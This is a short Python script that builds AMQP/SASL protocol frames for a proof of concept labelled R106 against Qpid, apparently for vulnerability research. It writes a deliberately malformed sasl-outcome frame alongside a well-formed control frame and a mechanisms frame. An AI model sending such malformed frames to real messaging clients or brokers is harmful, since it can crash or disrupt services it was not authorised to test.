#!/usr/bin/env python3
"""Generate the three AMQP/SASL frames used by the R106 PoC."""
import os
import struct

OUT = os.environ.get("WORK", "$WORK") + "/qpid/pocs_outcome"


def desc(code):
    return b"\x00\x53" + bytes([code])


def sym_raw(v):
    v = v.encode()
    return bytes([len(v)]) + v


def arr8_sym(items):
    body = b"".join(items)
    return b"\xe0" + bytes([len(body) + 2, len(items), 0xA3]) + body


def lst(items):
    body = b"".join(items)
    return b"\xc0" + bytes([len(body) + 1, len(items)]) + body


def frame(perf):
    return struct.pack(">IBBH", len(perf) + 8, 2, 0, 0) + perf


HDR_SASL = b"AMQP\x03\x01\x00\x00"

MECHS = HDR_SASL + frame(desc(0x40) + lst([arr8_sym([sym_raw("PLAIN")])]))
BAD_OUTCOME = frame(desc(0x44) + b"\xc0\x01\x00")
GOOD_OUTCOME = frame(desc(0x44) + lst([b"\x50\x01", b"\x40"]))

os.makedirs(OUT, exist_ok=True)
for name, data in {
    "mechs.bin": MECHS,
    "POC-malformed-outcome.bin": BAD_OUTCOME,
    "CTRL-good-outcome.bin": GOOD_OUTCOME,
}.items():
    with open(os.path.join(OUT, name), "wb") as f:
        f.write(data)
    print(name, len(data), data.hex())
